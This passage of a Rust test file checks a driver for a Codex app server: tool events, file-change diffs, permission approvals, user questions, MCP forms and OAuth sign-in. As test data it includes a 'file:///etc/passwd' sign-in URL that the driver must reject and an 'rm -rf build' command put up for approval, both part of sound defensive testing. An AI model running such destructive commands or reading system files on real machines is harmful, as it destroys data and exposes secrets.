        crate::team::QUICK_FIX,
        &[("rev", "Reviewer", true)],
    );
    let mut driver = ready();
    driver.run = Some((home.to_path_buf(), "lead".into()));
    turn(&mut driver, M1);
    crate::run::tests::write(&folder, "src/main.rs", "// edited\n");
    let reading = read(&mut driver, completed("completed"));
    let going = turn_starts(&reading.writes).remove(0);
    assert!(driver.held.is_some() && driver.turn.is_none());
    assert!(!driver.at_rest(), "the turn goes on");
    read(
        &mut driver,
        json!({"id": going["id"], "error": {"code": -32600, "message": "busy"}}),
    );
    assert!(driver.at_rest(), "its end is told");
}

#[test]
fn a_turn_codex_begins_by_itself_after_a_stop_is_shown_with_its_items() {
    let mut driver = stopped();
    let mut own = item("item/started", late_command("inProgress"));
    own["params"]["turnId"] = json!("turn-2");
    own["params"]["item"]["id"] = json!("exec-2");
    let out = events(&mut driver, &[turn_started("turn-2"), own]);
    assert_eq!(out[0], Event::TurnStarted { messages: vec![] });
    assert!(matches!(&out[1], Event::ToolStarted { call, .. } if call == "exec-2"));
}

#[test]
fn a_command_of_the_user_s_that_ends_after_its_turn_opens_no_turn() {
    let mut driver = ready();
    shell(&mut driver);
    events(
        &mut driver,
        &[
            shell_item("item/started", user_shell("inProgress")),
            shell_done("interrupted"),
        ],
    );
    let late = shell_item("item/completed", user_shell("completed"));
    assert_eq!(events(&mut driver, &[late]), []);
}

#[test]
fn a_file_change_finishes_with_each_file_created_updated_deleted_or_moved() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let changes = json!([
        {"path": "/work/demo/new.txt", "kind": {"type": "add"}, "diff": "hello\n"},
        {"path": "/work/demo/old.txt", "kind": {"type": "delete"}, "diff": "bye\n"},
        {"path": "/work/demo/src/a.rs", "kind": {"type": "update", "move_path": null},
         "diff": "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -1,3 +1,3 @@\n fn a() {\n-    1\n+    2\n }\n@@ -10 +10,2 @@\n-x\n+y\n+z\n\\ No newline at end of file\n"},
        {"path": "src/b.rs", "kind": {"type": "update", "move_path": "src/c.rs"},
         "diff": "@@ -1 +1 @@\n-b\n+c\n"},
        {"path": "/work/demo/later.txt", "kind": {"type": "symlink"}, "diff": ""}
    ]);
    let started =
        json!({"type": "fileChange", "id": "call_p", "changes": [], "status": "inProgress"});
    let mut done = started.clone();
    done["changes"] = changes.clone();
    done["status"] = json!("completed");
    let out = events(
        &mut driver,
        &[
            item("item/started", started),
            notification(
                "item/fileChange/patchUpdated",
                json!({"itemId": "call_p", "changes": changes}),
            ),
            item("item/completed", done),
        ],
    );
    assert!(
        matches!(&out[0], Event::ToolStarted { kind: ToolKind::Edit, name, .. } if name == "fileChange")
    );
    // The input grows with the patch, whole each time.
    assert!(
        matches!(&out[2], Event::ToolInput { input: Some(input), delta: None, .. }
        if input["changes"].as_array().unwrap().len() == 5)
    );
    let Event::ToolFinished {
        changes,
        error: false,
        ..
    } = &out[3]
    else {
        panic!("{out:?}");
    };
    assert_eq!(changes.len(), 4, "a kind it does not know is left out");
    assert_eq!(changes[0].kind, ChangeKind::Create);
    assert_eq!(changes[0].content.as_deref(), Some("hello\n"));
    assert_eq!(changes[1].kind, ChangeKind::Delete);
    assert_eq!(changes[1].content, None);
    assert_eq!(changes[2].kind, ChangeKind::Update);
    assert_eq!(
        changes[2].hunks,
        [
            Hunk {
                old_start: 1,
                old_lines: 3,
                new_start: 1,
                new_lines: 3,
                lines: vec![
                    " fn a() {".into(),
                    "-    1".into(),
                    "+    2".into(),
                    " }".into()
                ],
            },
            Hunk {
                old_start: 10,
                old_lines: 1,
                new_start: 10,
                new_lines: 2,
                lines: vec!["-x".into(), "+y".into(), "+z".into()],
            }
        ]
    );
    assert_eq!(changes[3].kind, ChangeKind::Move);
    let project = Path::new("/work/demo");
    let absolute = |path: &str| project.join(path).to_string_lossy().to_string();
    assert_eq!(changes[3].path, absolute("src/b.rs"), "made absolute");
    assert_eq!(
        changes[3].to.as_deref(),
        Some(absolute("src/c.rs").as_str())
    );
    assert_eq!(changes[3].hunks[0].lines, ["-b", "+c"]);

    // A change the user declined changes nothing.
    turn(&mut driver, M2);
    let out = events(
        &mut driver,
        &[item(
            "item/completed",
            json!({"type": "fileChange", "id": "call_q", "status": "declined",
                   "changes": [{"path": "/x", "kind": {"type": "add"}, "diff": "x"}]}),
        )],
    );
    assert!(
        matches!(&out[2], Event::ToolFinished { error: true, changes, .. } if changes.is_empty())
    );
}

#[test]
fn an_mcp_call_and_the_other_tools_are_sorted_by_what_they_do() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let out = events(
        &mut driver,
        &[
            item(
                "item/started",
                json!({"type": "mcpToolCall", "id": "call_m", "server": "docs", "tool": "search",
                       "arguments": {"q": "x"}, "status": "inProgress"}),
            ),
            notification(
                "item/mcpToolCall/progress",
                json!({"itemId": "call_m", "message": "half way"}),
            ),
            item(
                "item/completed",
                json!({"type": "mcpToolCall", "id": "call_m", "server": "docs", "tool": "search",
                       "status": "completed", "result": {"content": [
                           {"type": "text", "text": "found"}, {"type": "image", "data": "..."}]}}),
            ),
            item(
                "item/completed",
                json!({"type": "mcpToolCall", "id": "call_n", "server": "docs", "tool": "search",
                       "status": "failed", "error": {"message": "server gone"}}),
            ),
            item(
                "item/started",
                json!({"type": "webSearch", "id": "ws", "query": "rust"}),
            ),
            item(
                "item/started",
                json!({"type": "imageView", "id": "iv", "path": "/a.png"}),
            ),
            item(
                "item/started",
                json!({"type": "collabAgentToolCall", "id": "co", "tool": "spawnAgent", "prompt": "help"}),
            ),
            item("item/started", json!({"type": "somethingNew", "id": "sn"})),
            item(
                "item/started",
                json!({"type": "userMessage", "id": "um", "content": []}),
            ),
        ],
    );
    assert!(
        matches!(&out[0], Event::ToolStarted { kind: ToolKind::Mcp, name, .. } if name == "mcp__docs__search")
    );
    assert!(matches!(&out[1], Event::ToolInput { input: Some(input), .. } if input["q"] == "x"));
    assert!(
        matches!(&out[2], Event::ToolFinished { output, error: false, .. } if output == "found\n[image]")
    );
    assert!(
        matches!(&out[5], Event::ToolFinished { output, error: true, .. } if output == "server gone")
    );
    let kinds: Vec<ToolKind> = out
        .iter()
        .skip(6)
        .filter_map(|e| match e {
            Event::ToolStarted { kind, .. } => Some(*kind),
            _ => None,
        })
        .collect();
    assert_eq!(kinds, [ToolKind::Web, ToolKind::Read, ToolKind::Agent]);
    assert_eq!(out.len(), 12, "nothing for what is no tool: {out:?}");
}

/// Codex keeps no list in its record, so only the running session tells it.
#[test]
fn the_snapshot_tells_the_list_the_record_lacks() {
    let mut driver = ready();
    let mut out = turn(&mut driver, M1);
    out.extend(events(
        &mut driver,
        &[notification(
            "turn/plan/updated",
            json!({"turnId": "turn-1", "plan": [
                {"step": "Read", "status": "completed"},
                {"step": "Write", "status": "inProgress"}]}),
        )],
    ));
    let plan = crate::integrated::tests::snapshot_after(&[M1], out)
        .plan
        .unwrap();
    assert_eq!(plan.messages, [M1]);
    assert_eq!(plan.steps.len(), 2);
    assert_eq!(plan.steps[1].status, StepStatus::Active);
}

#[test]
fn a_plan_the_turn_s_diff_and_its_steps() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let out = events(
        &mut driver,
        &[
            notification(
                "turn/plan/updated",
                json!({"turnId": "turn-1", "explanation": null, "plan": [
                    {"step": "Read", "status": "completed"},
                    {"step": "Write", "status": "inProgress"},
                    {"step": "Test", "status": "pending"},
                    {"step": "Ship", "status": "somethingNew"}]}),
            ),
            notification("item/plan/delta", json!({"itemId": "p", "delta": "- one"})),
            item(
                "item/completed",
                json!({"type": "plan", "id": "p", "text": "- one\n- two"}),
            ),
            notification(
                "turn/diff/updated",
                json!({"turnId": "turn-1", "diff": "diff --git a/x b/x\n"}),
            ),
        ],
    );
    let Event::Plan {
        steps, text: None, ..
    } = &out[0]
    else {
        panic!("{out:?}");
    };
    let statuses: Vec<StepStatus> = steps.iter().map(|s| s.status).collect();
    assert_eq!(
        statuses,
        [
            StepStatus::Done,
            StepStatus::Active,
            StepStatus::Pending,
            StepStatus::Pending
        ]
    );
    assert!(matches!(&out[1], Event::Plan { text: Some(text), .. } if text == "- one\n- two"));
    assert_eq!(
        out[2],
        Event::TurnDiff {
            diff: "diff --git a/x b/x\n".into(),
            truncated: false
        }
    );
    assert_eq!(out.len(), 3);
}

fn offered(event: &Event) -> Vec<(Choice, Option<String>)> {
    match event {
        Event::PermissionAsked { choices, .. } => choices
            .iter()
            .map(|offer| (offer.choice, offer.remembers.clone()))
            .collect(),
        _ => panic!("{event:?}"),
    }
}

fn server_request(id: i64, method: &str, params: Value) -> Value {
    json!({"id": id, "method": method, "params": params})
}

#[test]
fn approvals_offer_the_neutral_choices_and_say_what_each_remembers() {
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[item(
            "item/started",
            json!({"type": "commandExecution", "id": "call_1", "command": "touch a", "cwd": "/work/demo", "status": "inProgress"}),
        )],
    );
    let out = events(
        &mut driver,
        &[
            server_request(
                0,
                "item/commandExecution/requestApproval",
                json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "call_1",
                       "command": "touch a", "cwd": "/work/demo", "reason": "to write a file",
                       "proposedExecpolicyAmendment": ["touch"]}),
            ),
            server_request(
                1,
                "item/commandExecution/requestApproval",
                json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "call_2",
                       "command": "curl x", "networkApprovalContext": {"host": "x.dev", "protocol": "https"},
                       "proposedNetworkPolicyAmendments": [{"action": "allow", "host": "x.dev"}]}),
            ),
            server_request(
                2,
                "item/fileChange/requestApproval",
                json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "call_1", "grantRoot": "/work/demo/src"}),
            ),
            server_request(
                3,
                "item/permissions/requestApproval",
                json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "call_1", "cwd": "/work/demo",
                       "permissions": {"network": {"enabled": true}, "fileSystem": {"write": ["/tmp/out"]}}}),
            ),
            server_request(
                4,
                "mcpServer/elicitation/request",
                json!({"threadId": THREAD, "turnId": "turn-1", "serverName": "docs", "mode": "form",
                       "message": "Allow the docs MCP server to run tool \"search\"?",
                       "requestedSchema": {"type": "object", "properties": {}},
                       "_meta": {"codex_approval_kind": "mcp_tool_call", "persist": ["session", "always"],
                                 "tool_name": "search", "tool_params": {"q": "x"}}}),
            ),
        ],
    );
    let command = &out[0];
    let Event::PermissionAsked {
        request,
        call,
        tool,
        input,
        description,
        ..
    } = command
    else {
        panic!("{out:?}");
    };
    assert_eq!(*request, key(&driver, "0"));
    assert_eq!(call.as_deref(), Some("call_1"));
    assert_eq!(tool, "commandExecution");
    assert_eq!(input["command"], "touch a", "the call's input");
    assert_eq!(description.as_deref(), Some("to write a file"));
    assert_eq!(
        offered(command),
        [
            (Choice::Allow, None),
            (
                Choice::AllowSession,
                Some("touch a for the rest of this session".into())
            ),
            (
                Choice::AllowAlways,
                Some("commands that start with touch in Codex's rules, from now on".into())
            ),
            (Choice::Deny, None),
            (Choice::Cancel, None),
        ]
    );
    assert!(matches!(&out[1], Event::PermissionAsked { path: Some(host), .. } if host == "x.dev"));
    assert_eq!(
        offered(&out[1])[2].1.as_deref(),
        Some("network access to x.dev in Codex's network policy, from now on")
    );
    let file: Vec<Choice> = offered(&out[2]).into_iter().map(|(c, _)| c).collect();
    assert_eq!(
        file,
        [
            Choice::Allow,
            Choice::AllowSession,
            Choice::Deny,
            Choice::Cancel
        ]
    );
    assert_eq!(
        offered(&out[2])[1].1.as_deref(),
        Some("changes under /work/demo/src for the rest of this session")
    );
    assert_eq!(
        offered(&out[3]),
        [
            (
                Choice::Allow,
                Some("network access, writing to /tmp/out for the rest of this turn".into())
            ),
            (
                Choice::AllowSession,
                Some("network access, writing to /tmp/out for the rest of this session".into())
            ),
            (Choice::Deny, None),
        ]
    );
    assert!(matches!(&out[4], Event::PermissionAsked { tool, input, .. }
        if tool == "mcp__docs__search" && input["q"] == "x"));
    assert_eq!(offered(&out[4]).len(), 5);

    // Each answer is the decision the choice means, under the server's id.
    let answer = |driver: &mut AppServer, request: &str, choice| -> Value {
        let request = key(driver, request);
        serde_json::from_str(&driver.answer(&request, choice, Some("ignored")).unwrap()).unwrap()
    };
    let line = answer(&mut driver, "0", Choice::AllowAlways);
    assert_eq!(line["id"], 0);
    assert_eq!(
        line["result"]["decision"],
        json!({"acceptWithExecpolicyAmendment": {"execpolicy_amendment": ["touch"]}})
    );
    assert!(
        driver
            .answer(&key(&driver, "0"), Choice::Allow, None)
            .is_err(),
        "answered once"
    );
    let line = answer(&mut driver, "1", Choice::AllowAlways);
    assert_eq!(
        line["result"]["decision"]["applyNetworkPolicyAmendment"]["network_policy_amendment"]
            ["host"],
        "x.dev"
    );
    assert!(
        driver
            .answer(&key(&driver, "2"), Choice::AllowAlways, None)
            .is_err(),
        "not offered"
    );
    assert_eq!(
        answer(&mut driver, "2", Choice::Cancel)["result"]["decision"],
        "cancel"
    );
    let line = answer(&mut driver, "3", Choice::AllowSession);
    assert_eq!(line["result"]["scope"], "session");
    assert_eq!(line["result"]["permissions"]["network"]["enabled"], true);
    let line = answer(&mut driver, "4", Choice::AllowSession);
    assert_eq!(
        line["result"],
        json!({"action": "accept", "content": null, "_meta": {"persist": "session"}})
    );
}

#[test]
fn a_command_with_nothing_proposed_offers_nothing_to_keep_from_now_on() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let out = events(
        &mut driver,
        &[server_request(
            7,
            "item/commandExecution/requestApproval",
            json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "c", "command": "rm -rf build",
                   "availableDecisions": ["accept", "cancel"]}),
        )],
    );
    let choices: Vec<Choice> = offered(&out[0]).into_iter().map(|(c, _)| c).collect();
    assert_eq!(
        choices,
        [
            Choice::Allow,
            Choice::AllowSession,
            Choice::Deny,
            Choice::Cancel
        ]
    );
    let line: Value = serde_json::from_str(
        &driver
            .answer(&key(&driver, "7"), Choice::Deny, None)
            .unwrap(),
    )
    .unwrap();
    assert_eq!(line["result"]["decision"], "decline");
}

#[test]
fn each_process_keys_its_requests_apart_though_the_server_numbers_them_the_same() {
    // Codex numbers its requests from 0 in each process: an earlier run's
    // request and a later run's under the same number are two requests.
    let ask = |command: &str| {
        server_request(
            0,
            "item/commandExecution/requestApproval",
            json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "c", "command": command}),
        )
    };
    let mut earlier = ready();
    turn(&mut earlier, M1);
    let mut later = ready();
    turn(&mut later, M1);
    let first = events(&mut earlier, &[ask("ls")]);
    let second = events(&mut later, &[ask("rm -rf build")]);
    let request = |event: &Event| match event {
        Event::PermissionAsked { request, .. } => request.clone(),
        other => panic!("{other:?}"),
    };
    let (first, second) = (request(&first[0]), request(&second[0]));
    assert_ne!(first, second);
    assert!(first.ends_with("-0") && second.ends_with("-0"));
    // An answer goes only to the process that asked it, under the
    // server's own id.
    assert!(later.answer(&first, Choice::Allow, None).is_err());
    let line: Value =
        serde_json::from_str(&later.answer(&second, Choice::Deny, None).unwrap()).unwrap();
    assert_eq!(line["id"], 0);
    assert_eq!(line["result"]["decision"], "decline");
}

#[test]
fn a_question_takes_options_words_and_secrets_and_a_reply_by_id() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let out = events(
        &mut driver,
        &[server_request(
            5,
            "item/tool/requestUserInput",
            json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "call_q", "isBlocking": true,
            "questions": [
              {"id": "colour", "header": "Colour", "question": "Which colour?",
               "options": [{"label": "Red", "description": "warm"}, {"label": "Blue", "description": ""}]},
              {"id": "token", "header": "", "question": "Your token?", "isSecret": true, "options": null},
              {"id": "name", "header": "Name", "question": "Name it?", "isOther": true,
               "options": [{"label": "Default", "description": ""}]}
            ]}),
        )],
    );
    let Event::QuestionAsked {
        request,
        call,
        questions,
        ..
    } = &out[0]
    else {
        panic!("{out:?}");
    };
    assert_eq!(*request, key(&driver, "5"));
    assert_eq!(call.as_deref(), Some("call_q"));
    assert_eq!(questions[0].options[0].description.as_deref(), Some("warm"));
    assert_eq!(questions[0].options[1].description, None);
    assert!(!questions[0].other, "options only");
    assert!(!questions[0].secret);
    assert!(questions[1].secret);
    assert!(questions[1].other, "no options: the user's own words");
    assert_eq!(questions[1].header, None);
    assert!(questions[2].other);
    assert!(
        driver
            .answer(&key(&driver, "5"), Choice::Allow, None)
            .is_err(),
        "a reply, not a permission"
    );
    let request = key(&driver, "5");
    assert!(driver
        .reply_checked(&request, Some(&[vec!["Red".into()]]), &|| panic!(
            "invalid answers cannot commit a move"
        ))
        .is_err());
    let refused = driver.reply_checked(&request, None, &|| {
        Err(crate::integrated::Unused::Busy("going back".into()))
    });
    assert!(matches!(refused, Err(crate::integrated::Unused::Busy(_))));
    let error = driver
        .reply(
            &key(&driver, "5"),
            Some(&[vec!["Green".into()], vec!["x".into()], vec!["y".into()]]),
        )
        .unwrap_err();
    assert!(error.contains("not one of the options"), "{error}");
    let line: Value = serde_json::from_str(
        &driver
            .reply(
                &key(&driver, "5"),
                Some(&[
                    vec!["Red".into()],
                    vec!["hunter2".into()],
                    vec!["Mine".into()],
                ]),
            )
            .unwrap(),
    )
    .unwrap();
    assert_eq!(line["id"], 5);
    assert_eq!(
        line["result"]["answers"],
        json!({"colour": {"answers": ["Red"]}, "token": {"answers": ["hunter2"]},
               "name": {"answers": ["Mine"]}})
    );

    // Declining answers nothing.
    events(
        &mut driver,
        &[server_request(
            6,
            "item/tool/requestUserInput",
            json!({"turnId": "turn-1", "itemId": "q", "questions": [{"id": "a", "header": "", "question": "?"}]}),
        )],
    );
    let line: Value =
        serde_json::from_str(&driver.reply(&key(&driver, "6"), None).unwrap()).unwrap();
    assert_eq!(line["result"], json!({"answers": {}}));
}

#[test]
fn a_reply_in_the_chat_declines_the_question_with_no_answers() {
    let mut driver = ready();
    turn(&mut driver, M1);
    assert!(driver.steers_replies());
    assert!(
        driver.reply_in_chat(&key(&driver, "7")).is_err(),
        "nothing asked"
    );
    events(
        &mut driver,
        &[server_request(
            7,
            "item/tool/requestUserInput",
            json!({"turnId": "turn-1", "itemId": "q", "questions": [{"id": "colour", "header": "Colour", "question": "Which colour?",
                   "options": [{"label": "Red", "description": ""}, {"label": "Blue", "description": ""}]}]}),
        )],
    );
    let line: Value =
        serde_json::from_str(&driver.reply_in_chat(&key(&driver, "7")).unwrap()).unwrap();
    assert_eq!(line, json!({"id": 7, "result": {"answers": {}}}));
    assert!(
        driver.reply_in_chat(&key(&driver, "7")).is_err(),
        "settled once"
    );
    assert!(
        driver.reply(&key(&driver, "7"), None).is_err(),
        "settled once"
    );
}

#[test]
fn requests_it_does_not_handle_are_refused_and_forms_declined() {
    let mut driver = ready();
    for (id, method) in [
        (10, "item/tool/call"),
        (11, "account/chatgptAuthTokens/refresh"),
        (12, "attestation/generate"),
        (13, "execCommandApproval"),
        (14, "somethingFromALaterVersion"),
    ] {
        let reading = read(&mut driver, server_request(id, method, json!({})));
        assert!(reading.events.is_empty(), "{method}");
        let line: Value = serde_json::from_str(&reading.writes[0]).unwrap();
        assert_eq!(line["id"], id);
        assert_eq!(line["error"]["code"], -32601, "{method}");
    }
    // A string id goes back as it came.
    let reading = read(
        &mut driver,
        json!({"id": "req-a", "method": "item/tool/call", "params": {}}),
    );
    assert_eq!(
        serde_json::from_str::<Value>(&reading.writes[0]).unwrap()["id"],
        "req-a"
    );

    let reading = read(
        &mut driver,
        server_request(
            15,
            "mcpServer/elicitation/request",
            json!({"serverName": "forms", "mode": "url", "message": "Sign in",
                   "url": "ftp://example.com/consent", "elicitationId": "e-1"}),
        ),
    );
    let line: Value = serde_json::from_str(&reading.writes[0]).unwrap();
    assert_eq!(line["result"]["action"], "decline");
    assert!(
        matches!(&reading.events[0], Event::Notice { level: NoticeLevel::Warning, message, .. }
        if message.contains("forms"))
    );
}

fn form_request(id: i64, schema: Value) -> Value {
    server_request(
        id,
        "mcpServer/elicitation/request",
        json!({"threadId": THREAD, "turnId": "turn-1", "serverName": "tickets", "mode": "form",
               "message": "Name the ticket", "requestedSchema": schema}),
    )
}

#[test]
fn a_form_from_an_mcp_server_is_asked_as_questions_and_accepted_or_declined() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let schema = json!({"type": "object", "properties": {
        "title": {"type": "string", "title": "Title"},
        "urgent": {"type": "boolean"}
    }});
    let out = events(&mut driver, &[form_request(20, schema.clone())]);
    let Event::QuestionAsked {
        request, questions, ..
    } = &out[..].first().unwrap()
    else {
        panic!("{out:?}");
    };
    assert_eq!(*request, key(&driver, "20"));
    assert_eq!(questions.len(), 2);
    assert_eq!(
        questions[0].question,
        "The tickets MCP server asks: Name the ticket. Title"
    );
    assert_eq!(questions[1].question, "The tickets MCP server asks: urgent");
    assert!(driver
        .answer(&key(&driver, "20"), Choice::Allow, None)
        .is_err());
    let error = driver
        .reply(
            &key(&driver, "20"),
            Some(&[vec!["Crash".into()], vec!["Maybe".into()]]),
        )
        .unwrap_err();
    assert!(error.contains("not one of the options"), "{error}");
    let line: Value = serde_json::from_str(
        &driver
            .reply(
                &key(&driver, "20"),
                Some(&[vec!["Crash".into()], vec!["Yes".into()]]),
            )
            .unwrap(),
    )
    .unwrap();
    assert_eq!(
        line,
        json!({"id": 20, "result": {"action": "accept", "content": {"title": "Crash", "urgent": true}}})
    );
    assert!(
        driver.reply(&key(&driver, "20"), None).is_err(),
        "settled once"
    );

    events(&mut driver, &[form_request(21, schema)]);
    let line: Value =
        serde_json::from_str(&driver.reply(&key(&driver, "21"), None).unwrap()).unwrap();
    assert_eq!(
        line,
        json!({"id": 21, "result": {"action": "decline", "content": null}})
    );
}

#[test]
fn a_form_field_left_blank_that_is_not_required_is_left_out_of_the_answer() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let schema = json!({"type": "object", "required": ["title"], "properties": {
        "title": {"type": "string", "title": "Title"},
        "notes": {"type": "string", "title": "Notes"}
    }});
    let out = events(&mut driver, &[form_request(24, schema)]);
    let Event::QuestionAsked { questions, .. } = &out[..].first().unwrap() else {
        panic!("{out:?}");
    };
    // The fields come sorted, as the request's line gives them.
    let optional: Vec<(Option<&str>, bool)> = questions
        .iter()
        .map(|q| (q.header.as_deref(), q.optional))
        .collect();
    assert_eq!(optional, [(Some("Notes"), true), (Some("Title"), false)]);
    let error = driver
        .reply(
            &key(&driver, "24"),
            Some(&[vec!["Some notes".into()], vec![]]),
        )
        .unwrap_err();
    assert!(error.contains("Title has no answer"), "{error}");
    let line: Value = serde_json::from_str(
        &driver
            .reply(&key(&driver, "24"), Some(&[vec![], vec!["Crash".into()]]))
            .unwrap(),
    )
    .unwrap();
    assert_eq!(
        line,
        json!({"id": 24, "result": {"action": "accept", "content": {"title": "Crash"}}})
    );
}

#[test]
fn a_form_left_open_is_cancelled_by_a_message_or_the_turn_ending() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let schema = json!({"type": "object", "properties": {}});
    events(&mut driver, &[form_request(22, schema.clone())]);
    let line: Value =
        serde_json::from_str(&driver.reply_in_chat(&key(&driver, "22")).unwrap()).unwrap();
    assert_eq!(
        line,
        json!({"id": 22, "result": {"action": "cancel", "content": null}})
    );
    assert!(
        driver.reply_in_chat(&key(&driver, "22")).is_err(),
        "settled once"
    );

    events(&mut driver, &[form_request(23, schema)]);
    let reading = read(&mut driver, completed("interrupted"));
    assert_eq!(
        reading.events[0],
        Event::Withdrawn {
            request: key(&driver, "23")
        }
    );
    let line: Value = serde_json::from_str(&reading.writes[0]).unwrap();
    assert_eq!(
        line,
        json!({"id": 23, "result": {"action": "cancel", "content": null}})
    );
}

#[test]
fn a_server_that_needs_signing_in_again_is_offered_a_sign_in() {
    let mut driver = ready();
    let out = events(
        &mut driver,
        &[notification(
            "mcpServer/startupStatus/updated",
            json!({"name": "my docs", "status": "failed", "error": "token expired",
                   "failureReason": "reauthenticationRequired"}),
        )],
    );
    assert_eq!(
        out,
        [Event::McpSignIn {
            server: "my docs".into(),
            state: SignInState::Needed,
            error: None,
            login: Some("codex mcp login 'my docs'".into()),
        }]
    );
}

#[test]
fn an_unnamed_server_that_needs_signing_in_again_is_only_said() {
    let mut driver = ready();
    let out = events(
        &mut driver,
        &[notification(
            "mcpServer/startupStatus/updated",
            json!({"name": " ", "status": "failed", "error": null,
                   "failureReason": "reauthenticationRequired"}),
        )],
    );
    assert_eq!(
        out,
        [Event::Notice {
            reviewer_outage: None,
            level: NoticeLevel::Warning,
            message: "An MCP server needs you to sign in again".into(),
        }]
    );
}

/// Asks to sign in to `server` and has Codex answer with `result`: the
/// reply the window gets and the events.
fn sign_in(
    driver: &mut AppServer,
    server: &str,
    result: Value,
) -> (Result<Value, String>, Vec<Event>) {
    let Sending::Request { line, key } = driver
        .control(&Control::SignIn {
            server: server.into(),
        })
        .unwrap()
    else {
        panic!("a sign-in is a request to Codex");
    };
    let sent: Value = serde_json::from_str(&line).unwrap();
    assert_eq!(sent["method"], "mcpServer/oauth/login");
    assert_eq!(sent["params"], json!({"name": server, "threadId": THREAD}));
    let reading = read(driver, json!({"id": sent["id"], "result": result}));
    let reply = reading
        .replies
        .into_iter()
        .find(|(id, _)| *id == key)
        .expect("the window's reply")
        .1;
    (reply, reading.events)
}

#[test]
fn signing_in_hands_the_window_the_page_and_tells_how_it_ended() {
    let mut driver = ready();
    let (reply, out) = sign_in(
        &mut driver,
        "linear",
        json!({"authorizationUrl": "https://linear.app/oauth/authorize?state=1", "loginId": "l1"}),
    );
    assert_eq!(
        reply,
        Ok(json!({"url": "https://linear.app/oauth/authorize?state=1"}))
    );
    assert_eq!(
        out,
        [Event::McpSignIn {
            server: "linear".into(),
            state: SignInState::SigningIn,
            error: None,
            login: Some("codex mcp login linear".into()),
        }]
    );
    let done = events(
        &mut driver,
        &[notification(
            "mcpServer/oauthLogin/completed",
            json!({"name": "linear", "threadId": THREAD, "loginId": "l1", "success": true}),
        )],
    );
    assert_eq!(
        done,
        [Event::McpSignIn {
            server: "linear".into(),
            state: SignInState::Done,
            error: None,
            login: Some("codex mcp login linear".into()),
        }]
    );
    // One the window did not start is not its to tell.
    let other = events(
        &mut driver,
        &[notification(
            "mcpServer/oauthLogin/completed",
            json!({"name": "linear", "threadId": null, "success": true}),
        )],
    );
    assert_eq!(other, []);
}

#[test]
fn a_sign_in_that_fails_says_why() {
    let mut driver = ready();
    let (reply, _) = sign_in(
        &mut driver,
        "linear",
        json!({"authorizationUrl": "https://linear.app/oauth/authorize"}),
    );
    assert!(reply.is_ok(), "{reply:?}");
    let failed = events(
        &mut driver,
        &[notification(
            "mcpServer/oauthLogin/completed",
            json!({"name": "linear", "threadId": THREAD, "success": false,
                   "error": "the page was closed"}),
        )],
    );
    assert_eq!(
        failed,
        [Event::McpSignIn {
            server: "linear".into(),
            state: SignInState::Failed,
            error: Some("the page was closed".into()),
            login: Some("codex mcp login linear".into()),
        }]
    );
}

#[test]
fn a_retried_sign_in_hears_only_its_own_end() {
    let mut driver = ready();
    for login in ["l1", "l2"] {
        let (reply, _) = sign_in(
            &mut driver,
            "linear",
            json!({"authorizationUrl": "https://linear.app/oauth/authorize", "loginId": login}),
        );
        assert!(reply.is_ok(), "{reply:?}");
    }
    let first = events(
        &mut driver,
        &[notification(
            "mcpServer/oauthLogin/completed",
            json!({"name": "linear", "threadId": THREAD, "loginId": "l1", "success": false,
                   "error": "timed out"}),
        )],
    );
    assert_eq!(first, []);
    let second = events(
        &mut driver,
        &[notification(
            "mcpServer/oauthLogin/completed",
            json!({"name": "linear", "threadId": THREAD, "loginId": "l2", "success": true}),
        )],
    );
    assert_eq!(
        second,
        [Event::McpSignIn {
            server: "linear".into(),
            state: SignInState::Done,
            error: None,
            login: Some("codex mcp login linear".into()),
        }]
    );
}

#[test]
fn a_sign_in_page_not_on_the_web_is_never_handed_on() {
    let mut driver = ready();
    let (reply, out) = sign_in(
        &mut driver,
        "linear",
        json!({"authorizationUrl": "file:///etc/passwd"}),
    );
    assert!(reply.is_err(), "{reply:?}");
    assert_eq!(
        out,
        [Event::McpSignIn {
            server: "linear".into(),
            state: SignInState::Failed,
            error: Some("Codex gave no web page to sign in on".into()),
            login: Some("codex mcp login linear".into()),
        }]
    );
}

fn page_request(id: i64, url: &str) -> Value {
    server_request(
        id,
        "mcpServer/elicitation/request",
        json!({"threadId": THREAD, "turnId": "turn-1", "serverName": "linear",
               "mode": "url", "_meta": null, "elicitationId": "e1",
               "message": "Sign in to Linear", "url": url}),
    )
}

#[test]
fn a_page_to_open_is_asked_as_a_permission_and_answered_by_its_choice() {
    for (choice, action) in [(Choice::Allow, "accept"), (Choice::Deny, "decline")] {
        let mut driver = ready();
        turn(&mut driver, M1);
        let out = events(
            &mut driver,
            &[page_request(
                31,
                "https://linear.app/oauth/authorize?client_id=8f2c",
            )],
        );
        let [Event::PermissionAsked {
            request,
            tool,
            description,
            page,
            choices,
            ..
        }] = &out[..]
        else {
            panic!("{out:?}");
        };
        assert_eq!(tool, "linear");
        assert_eq!(description.as_deref(), Some("Sign in to Linear"));
        assert_eq!(
            page.as_deref(),
            Some("https://linear.app/oauth/authorize?client_id=8f2c")
        );
        assert_eq!(
            choices.iter().map(|offer| offer.choice).collect::<Vec<_>>(),
            [Choice::Allow, Choice::Deny]
        );
        let line: Value =
            serde_json::from_str(&driver.answer(request, choice, None).unwrap()).unwrap();
        assert_eq!(
            line,
            json!({"id": 31, "result": {"action": action, "content": null}})
        );
    }
}

#[test]
fn a_page_left_open_when_the_turn_ends_is_cancelled() {
    let mut driver = ready();
    turn(&mut driver, M1);
    events(&mut driver, &[page_request(32, "https://linear.app/a")]);
    let reading = read(&mut driver, completed("interrupted"));
    let line: Value = serde_json::from_str(&reading.writes[0]).unwrap();
    assert_eq!(
        line,
        json!({"id": 32, "result": {"action": "cancel", "content": null}})
    );
}

#[test]
